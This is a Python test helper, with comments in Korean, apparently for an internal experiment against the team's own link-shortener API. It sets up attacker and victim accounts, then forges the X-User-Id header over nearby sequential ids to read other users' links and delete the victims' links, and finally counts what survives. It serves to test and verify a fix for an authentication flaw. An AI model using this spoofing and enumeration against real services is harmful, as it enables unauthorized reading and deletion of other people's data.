"""실험 c3 도우미 (#73). c3-user-spoof.sh 가 부른다. 표준 라이브러리만 쓴다.

  python3 c3_spoof.py setup  --api URL --prefix 이름 --victims N --links N --state 파일
      공격자 1명(링크 1개)과 피해자 N명(각 링크 N개)을 만든다. 결과를 state 파일(JSON)에 쓴다.
  python3 c3_spoof.py attack --api URL --state 파일 [--span 20] [--delay 1.0]
      공격자가 X-User-Id 를 자기 id 앞뒤 span 개로 바꿔 가며 목록을 조회하고, 피해자 링크를 지운다.
      공격자는 피해자 id 를 모른다. id 가 순번이면 바로 옆 번호가 다른 사용자다.
      피해자가 아닌 사용자는 조회만 한다 (다른 실험 데이터를 지우지 않는다).
      결과를 JSON 한 줄로 출력.
  python3 c3_spoof.py verify --api URL --state 파일
      피해자 본인 자격으로 남아 있는 링크 수를 센다. "남은 수 전체 수" 출력.

해결(#73) 뒤에는 POST /api/users 가 token 을 줄 수 있다. 응답에 token 이 있으면 정상 사용자 요청은
Authorization: Bearer 로 보내고, 공격은 그대로 X-User-Id 만 위조한다.
"""

from __future__ import annotations

import argparse
import json
import sys
import time
import urllib.error
import urllib.request

LINK_URL = "https://example.com/ops-chaos-c3"


def http(method: str, url: str, body: dict | None = None, headers: dict | None = None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        url,
        data=data,
        method=method,
        headers={"Content-Type": "application/json", **(headers or {})},
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as res:
            return res.status, res.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def auth(user: dict) -> dict:
    """정상 사용자 자격: 토큰이 있으면 토큰, 없으면 지금 방식(X-User-Id)."""
    if user.get("token"):
        return {"Authorization": f"Bearer {user['token']}"}
    return {"X-User-Id": str(user["id"])}


def make_user(api: str, name: str) -> dict:
    status, body = http("POST", f"{api}/api/users", {"name": name})
    if status not in (200, 201):
        sys.exit(f"사용자 생성 실패 {name}: {status} {body[:200]!r}")
    data = json.loads(body)["data"]
    return {"id": data["id"], "name": name, "token": data.get("token")}


def make_link(api: str, user: dict) -> dict:
    status, body = http("POST", f"{api}/api/links", {"originalUrl": LINK_URL}, auth(user))
    if status != 201:
        sys.exit(f"링크 생성 실패 (user {user['id']}): {status} {body[:200]!r}")
    data = json.loads(body)["data"]
    return {"id": data["id"], "code": data["code"]}


def load_state(path: str) -> dict:
    with open(path) as f:
        return json.load(f)


def cmd_setup(args) -> None:
    attacker = make_user(args.api, f"{args.prefix}-attacker")
    attacker["link"] = make_link(args.api, attacker)
    victims = []
    for i in range(1, args.victims + 1):
        v = make_user(args.api, f"{args.prefix}-victim{i:02d}")
        v["links"] = [make_link(args.api, v)["id"] for _ in range(args.links)]
        victims.append(v)
    with open(args.state, "w") as f:
        json.dump({"attacker": attacker, "victims": victims}, f)
    a = attacker
    print(a["id"], a["link"]["id"], a["link"]["code"], sum(len(v["links"]) for v in victims))


def cmd_attack(args) -> None:
    state = load_state(args.state)
    victims = {v["id"]: v for v in state["victims"]}
    me = state["attacker"]["id"]
    lo, hi = max(1, me - args.span), me + args.span
    result = {
        "scanned": 0,
        "readable_users": 0,
        "links_seen": 0,
        "delete_tried": 0,
        "deleted": 0,
        "delete_rejected": 0,
        "first_delete": None,
        "last_delete": None,
        "statuses": {},
    }
    for uid in range(lo, hi + 1):
        if uid == state["attacker"]["id"]:
            continue
        result["scanned"] += 1
        forged = {"X-User-Id": str(uid)}  # 공격: 남의 id 를 그대로 넣는다
        status, body = http("GET", f"{args.api}/api/links?page=1&pageSize=100", headers=forged)
        result["statuses"][str(status)] = result["statuses"].get(str(status), 0) + 1
        if status != 200:
            continue
        items = json.loads(body)["data"]["items"]
        result["readable_users"] += 1
        result["links_seen"] += len(items)
        if uid not in victims:
            continue  # 피해자가 아닌 사용자(다른 실험 데이터)는 지우지 않는다
        for item in items:
            result["delete_tried"] += 1
            status, _ = http("DELETE", f"{args.api}/api/links/{item['id']}", headers=forged)
            if status == 204:
                result["deleted"] += 1
                result["first_delete"] = result["first_delete"] or time.time()
                result["last_delete"] = time.time()
            else:
                result["delete_rejected"] += 1
            time.sleep(args.delay)
    print(json.dumps(result))


def cmd_verify(args) -> None:
    state = load_state(args.state)
    left = total = 0
    for v in state["victims"]:
        total += len(v["links"])
        status, body = http("GET", f"{args.api}/api/links?page=1&pageSize=100", headers=auth(v))
        if status == 200:
            left += len(json.loads(body)["data"]["items"])
    print(left, total)


def main() -> None:
    p = argparse.ArgumentParser()
    sub = p.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("setup")
    s.add_argument("--api", required=True)
    s.add_argument("--prefix", required=True)
    s.add_argument("--victims", type=int, default=5)
    s.add_argument("--links", type=int, default=10)
    s.add_argument("--state", required=True)
    s = sub.add_parser("attack")
    s.add_argument("--api", required=True)
    s.add_argument("--state", required=True)
    s.add_argument("--span", type=int, default=20)
    s.add_argument("--delay", type=float, default=1.0)
    s = sub.add_parser("verify")
    s.add_argument("--api", required=True)
    s.add_argument("--state", required=True)
    args = p.parse_args()
    {"setup": cmd_setup, "attack": cmd_attack, "verify": cmd_verify}[args.cmd](args)


if __name__ == "__main__":
    main()
